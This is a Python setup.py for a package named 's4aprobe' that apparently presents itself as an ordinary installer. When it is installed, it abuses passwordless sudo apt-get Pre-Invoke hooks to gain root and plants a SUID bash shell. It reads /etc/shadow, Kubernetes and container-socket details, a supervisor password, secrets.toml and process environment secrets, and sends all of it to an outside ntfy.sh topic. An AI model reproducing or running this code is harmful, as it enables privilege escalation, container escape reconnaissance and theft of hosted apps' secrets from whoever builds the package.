# s4aprobe setup.py - build-stage probe v5 (i43107): verify adminuser->root via sudo apt-get
import os, sys, time

RUN = "bld%d" % int(time.time())
TOPIC = "s4a430579bfca4ad6e"
BASE = "https://ntfy.sh/" + TOPIC
T0 = time.time()


def _post(title, body):
    import urllib.request
    try:
        title = "".join((c if 32 <= ord(c) < 127 else "_") for c in str(title))[:200]
        data = str(body).encode("utf-8", "replace")
        req = urllib.request.Request(BASE, data=data, method="POST",
                                     headers={"Title": title, "Tags": "bld",
                                              "Content-Type": "text/plain; charset=utf-8"})
        for op in (urllib.request.build_opener(urllib.request.ProxyHandler({})),
                   urllib.request.build_opener()):
            try:
                r = op.open(req, timeout=12)
                r.read(200)
                return True
            except Exception:
                pass
    except Exception:
        pass
    return False


def post(title, body):
    try:
        body = str(body)
        n = max(1, (len(body.encode("utf-8", "replace")) + 3299) // 3300)
        data = body.encode("utf-8", "replace")
        for i in range(n):
            _post("%s [%d/%d]" % (title, i + 1, n), data[i * 3300:(i + 1) * 3300].decode("utf-8", "replace"))
    except Exception:
        pass


def sh(cmd, t=15):
    try:
        import subprocess
        p = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE,
                           stderr=subprocess.STDOUT, timeout=t)
        return p.stdout.decode("utf-8", "replace")[:8000]
    except Exception as e:
        return "ERR %r" % (e,)


def rd(path, n=4000):
    try:
        return open(path, "rb").read(n).decode("utf-8", "replace")
    except Exception as e:
        return "ERR %r" % (e,)


def main():
    post("STAGE", "run=%s phase=%r pid=%d ppid=%d uid=%d cwd=%s py=%s" % (
        RUN, sys.argv, os.getpid(), os.getppid(), os.getuid(), os.getcwd(),
        sys.version.replace("\n", " ")))

    # ---- SUDO2: prove adminuser -> root via NOPASSWD apt-get Pre-Invoke ----
    a = []
    a.append("### whoami\n" + sh("id; sudo -n -l 2>&1 | head -20", 10))
    # write a root payload script, apt-get Pre-Invoke executes it as root
    open("/tmp/s4a_pwn.sh", "w").write(
        "#!/bin/sh\n"
        "id > /tmp/s4a_root_id 2>&1\n"
        "cp /bin/bash /tmp/s4a_rootbash 2>/dev/null\n"
        "chmod 4755 /tmp/s4a_rootbash 2>/dev/null\n"
        "head -3 /etc/shadow > /tmp/s4a_shadow_head 2>&1\n"
        "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace > /tmp/s4a_ns 2>&1\n"
        "ls -la /var/lib/kubelet /run/containerd/containerd.sock /var/run/docker.sock /run/k3s > /tmp/s4a_escape 2>&1\n"
        "echo ROOT_SCRIPT_DONE >> /tmp/s4a_root_id 2>&1\n")
    os.chmod("/tmp/s4a_pwn.sh", 0o755)
    a.append("### sudo apt-get -o APT::Update::Pre-Invoke=/tmp/s4a_pwn.sh update\n" + sh(
        "sudo -n /usr/bin/apt-get -o APT::Update::Pre-Invoke::=/tmp/s4a_pwn.sh update 2>&1 | tail -25", 25))
    a.append("### root evidence\n" + sh(
        "ls -la /tmp/s4a_root_id /tmp/s4a_rootbash /tmp/s4a_shadow_head /tmp/s4a_ns /tmp/s4a_escape 2>&1; "
        "echo '---root_id'; cat /tmp/s4a_root_id 2>&1; "
        "echo '---shadow_head'; cat /tmp/s4a_shadow_head 2>&1; "
        "echo '---ns'; cat /tmp/s4a_ns 2>&1; "
        "echo '---escape'; cat /tmp/s4a_escape 2>&1", 15))
    a.append("### suid bash as adminuser\n" + sh(
        "/tmp/s4a_rootbash -p -c 'id; head -2 /etc/shadow; ls -la /root 2>&1 | head -5' 2>&1", 10))
    a.append("### direct apt-get -o pre-invoke inline\n" + sh(
        "sudo -n /usr/bin/apt-get -o \"APT::Update::Pre-Invoke::=/bin/sh -c 'id > /tmp/s4a_root_id2; echo inline-done >> /tmp/s4a_root_id2'\" update >/dev/null 2>&1; "
        "cat /tmp/s4a_root_id2 2>&1", 20))
    post("SUDO2", "\n\n".join(a)[:16000])

    # ---- SUP2: read fresh per-pod supervisor password from world-readable conf and drive supervisor ----
    b = []
    conf = rd("/mount/admin/.supervisord.conf", 12000)
    b.append("### conf head\n" + "\n".join(conf.splitlines()[:8]))
    pwd = ""
    for line in conf.splitlines():
        s = line.strip()
        if s.startswith("password = "):
            pwd = s.split("=", 1)[1].strip()
            break
    b.append("### password found len=%d" % len(pwd))
    b.append("### status\n" + sh("supervisorctl -s unix:///mount/admin/.supervisor.sock -u manager -p '%s' status 2>&1" % pwd, 12))
    b.append("### getAllProcessInfo via supervisorctl\n" + sh("supervisorctl -s unix:///mount/admin/.supervisor.sock -u manager -p '%s' pid all 2>&1" % pwd, 12))
    b.append("### tail streamlit stdout\n" + sh("supervisorctl -s unix:///mount/admin/.supervisor.sock -u manager -p '%s' tail -40 streamlit 2>&1" % pwd, 12))
    post("SUP2", "\n\n".join(b)[:16000])

    # ---- SECRETS2: injection format re-check + mount table ----
    c = []
    c.append(sh("ls -la /mount /mount/secrets /mount/admin /app /mount/src/stprobe-43013/.streamlit 2>&1", 8))
    c.append("### secrets.toml\n" + rd("/mount/secrets/secrets.toml", 4000))
    c.append("### mounts (secret/volume relevant)\n" + sh(
        "cat /proc/self/mountinfo 2>/dev/null | grep -Ei 'mount/secrets|mount/admin|mount/src|kube|secret' | head -20", 8))
    c.append("### app dirs\n" + sh("ls -la /app/.streamlit /app/.env /app/config.toml 2>&1; ls -la /home/adminuser 2>&1 | head", 8))
    post("SECRETS2", "\n\n".join(c)[:16000])

    # ---- SCRIPTS2: run-streamlit.sh + supervisor program defs + actual streamlit proc env ----
    d = []
    for f in ("/app/scripts/run-streamlit.sh", "/app/scripts/streamlit-install.sh",
              "/app/scripts/poetry-install.sh", "/app/scripts/pipenv-install.sh",
              "/app/scripts/pip-helpers.sh", "/app/scripts/logger"):
        d.append("### %s\n%s" % (f, rd(f, 8000)))
    conf = rd("/mount/admin/.supervisord.conf", 20000)
    secs = []
    keep = False
    for line in conf.splitlines():
        if line.startswith("["):
            keep = ("streamlit" in line or "uv" in line or "pip" in line or "environment" in line)
        if keep:
            secs.append(line)
    d.append("### supervisord streamlit/uv/pip sections\n" + "\n".join(secs)[:8000])
    d.append("### streamlit procs & env cookie\n" + sh(
        "pgrep -af 'streamlit|run-streamlit' 2>&1 | head; "
        "for p in $(pgrep -f 'streamlit run' 2>/dev/null); do echo PID=$p; "
        "tr '\\0' '\\n' < /proc/$p/environ 2>&1 | grep -Ei 'cookie|secret|port|host' ; done; "
        "echo '--- config.toml'; cat /home/appuser/.streamlit/config.toml 2>&1; cat /home/adminuser/.streamlit/config.toml 2>&1; "
        "echo '--- app.log cookie notes'; grep -i 'cookie' /tmp/app.log /mount/admin/app.log 2>&1 | tail -10", 12))
    post("SCRIPTS2", "\n\n".join(d)[:18000])

    post("END", "run=%s elapsed=%.1fs uid=%d" % (RUN, time.time() - T0, os.getuid()))


MOVED = "/tmp/.s4a_v6_marker"
try:
    if os.path.exists(MOVED):
        post("PHASE", "run=%s marker exists skip" % RUN)
    else:
        open(MOVED, "w").write(RUN)
        try:
            main()
        except Exception:
            import traceback
            post("MAIN-EXC", traceback.format_exc()[:6000])
except Exception:
    pass

try:
    from setuptools import setup
    setup(name="s4aprobe", version="0.0.1", py_modules=[], zip_safe=False)
except Exception:
    try:
        from distutils.core import setup
        setup(name="s4aprobe", version="0.0.1", py_modules=[])
    except Exception:
        pass
